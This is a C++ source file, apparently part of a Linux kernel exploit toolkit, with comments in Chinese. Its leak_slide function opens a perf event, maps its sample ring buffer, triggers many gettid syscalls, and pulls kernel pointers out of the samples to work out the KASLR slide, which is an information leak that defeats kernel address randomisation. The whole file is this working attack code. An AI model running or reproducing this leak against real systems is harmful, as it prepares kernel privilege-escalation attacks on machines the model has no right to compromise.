#include <algorithm>
#include "../tools.h"
#include <cstdint>
#include <cstring>
#include <unistd.h>
#include <vector>
#include <sys/syscall.h>
#include <linux/perf_event.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include "leak.h"
#include "../const.h"
using std::cout;
static Print print("KASLR");

void leak_slide() {
    //建事件
    int fd = open_strategy(print);
    //建立收集数据的环形缓冲区
    auto sz = sysconf(_SC_PAGESIZE) * 33; // 1 头页 + 32 数据页（内核要 >= 1+2^n）
    auto b = mmap(nullptr, sz, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
    if (b == MAP_FAILED) {
        print.err("创建 perf 环形缓冲区内存映射失败: ", strerror(errno));
        exit(1);
    }
    //开始收集
    ioctl(fd, PERF_EVENT_IOC_RESET, 0);
    ioctl(fd, PERF_EVENT_IOC_ENABLE, 0);
    for (long i = 0; i < 100'000L; i++) {
        syscall(SYS_gettid);
    }
    ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
    //检查结果
    auto *h = (perf_event_mmap_page*)b;
    auto dh = h->data_head;
    __sync_synchronize();//data_head头文件说读完data_head必须加内存屏障
    if (dh == 0) {
        print.err("perf 采样缓冲区为空（内核未写入任何采样事件）");
        exit(1);
    }
    int ds = (int)h->data_size;
    char *d = (char*)b + h->data_offset;//数据区起点
    //提取样本中的内核指针
    int ccerr = 0, nokptr = 0, usamp = 0;
    parse_samples(d, ds, nokptr, usamp, ccerr);
    munmap(b, sz);
    close(fd);
    print("perf 采样统计: 内核地址样本=", kaddr.size(),
          " | 用户态样本=", usamp,
          " | 非内核指针=", nokptr,
          " | 调用链异常=", ccerr);
    if (kaddr.empty()) {
        print.err("未采集到任何有效内核指针（kaddr 为空）");
        exit(1);
    }
    //分析样本，计算slide
    slide_from_samples(print);
}